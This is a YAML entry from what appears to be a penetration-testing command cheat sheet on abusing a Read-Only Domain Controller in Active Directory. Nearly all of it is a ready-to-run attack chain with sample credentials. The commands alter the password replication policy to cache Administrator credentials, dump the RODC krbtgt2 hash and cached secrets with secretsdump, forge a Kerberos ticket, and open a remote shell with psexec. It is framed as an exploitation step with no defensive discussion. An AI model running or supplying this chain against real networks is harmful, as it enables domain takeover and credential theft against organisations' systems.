---
description: |
  Read-Only Domain Controller (RODC) abuse — if you have write access to the RODC computer object, manipulate the Password Replication Policy to allow caching of privileged account credentials, dump the RODC krbtgt2 hash, and forge tickets scoped to that RODC.
commands:
  - have: Credentials
    cmd: |
      # Enumerate RODCs in the domain
      nxc ldap 10.10.10.27 -u sec_user -p 'P@ssw0rd' --rodc
      bloodyAD -d senshu.local -u sec_user -p 'P@ssw0rd' --host 10.10.10.27 get search --filter '(primaryGroupID=521)' --attr sAMAccountName

      # Read RODC password replication policy
      bloodyAD -d senshu.local -u sec_user -p 'P@ssw0rd' --host 10.10.10.27 get object 'CN=RODC01,OU=Domain Controllers,DC=senshu,DC=local' --attr msDS-RevealOnDemandGroup,msDS-NeverRevealGroup

      # Add target account to Allowed Replication Group (GenericWrite on RODC object required)
      bloodyAD -d senshu.local -u sec_user -p 'P@ssw0rd' --host 10.10.10.27 set object 'CN=RODC01,OU=Domain Controllers,DC=senshu,DC=local' msDS-RevealOnDemandGroup -v 'CN=Administrator,CN=Users,DC=senshu,DC=local'

      # Clear the Denied Replication Group to remove any existing deny entries
      bloodyAD -d senshu.local -u sec_user -p 'P@ssw0rd' --host 10.10.10.27 set object 'CN=RODC01,OU=Domain Controllers,DC=senshu,DC=local' msDS-NeverRevealGroup

      # Dump RODC krbtgt2 hash and cached credentials
      impacket-secretsdump senshu.local/sec_user:'P@ssw0rd'@RODC01.senshu.local

      # Forge a Silver Ticket using RODC krbtgt2 hash (access scoped to that RODC's services)
      impacket-ticketer -nthash <rodc_krbtgt2_hash> -domain-sid S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX -domain senshu.local -spn cifs/TARGET.senshu.local Administrator
      export KRB5CCNAME=Administrator.ccache
      impacket-psexec senshu.local/Administrator@TARGET.senshu.local -k -no-pass
phase:
  - Exploitation
target_os:
  - Windows
services:
  - Active_Directory
  - Kerberos
  - LDAP
techniques:
  - Credential_Theft
  - Ticket_Forgery
references:
  - https://github.com/CravateRouge/bloodyAD
  - https://seriotonctf.github.io/BloodyAD-Cheatsheet/
  - https://github.com/fortra/impacket
  - https://www.netexec.wiki/
  - https://adsecurity.org/?p=3592
  - https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/rodc.html
---
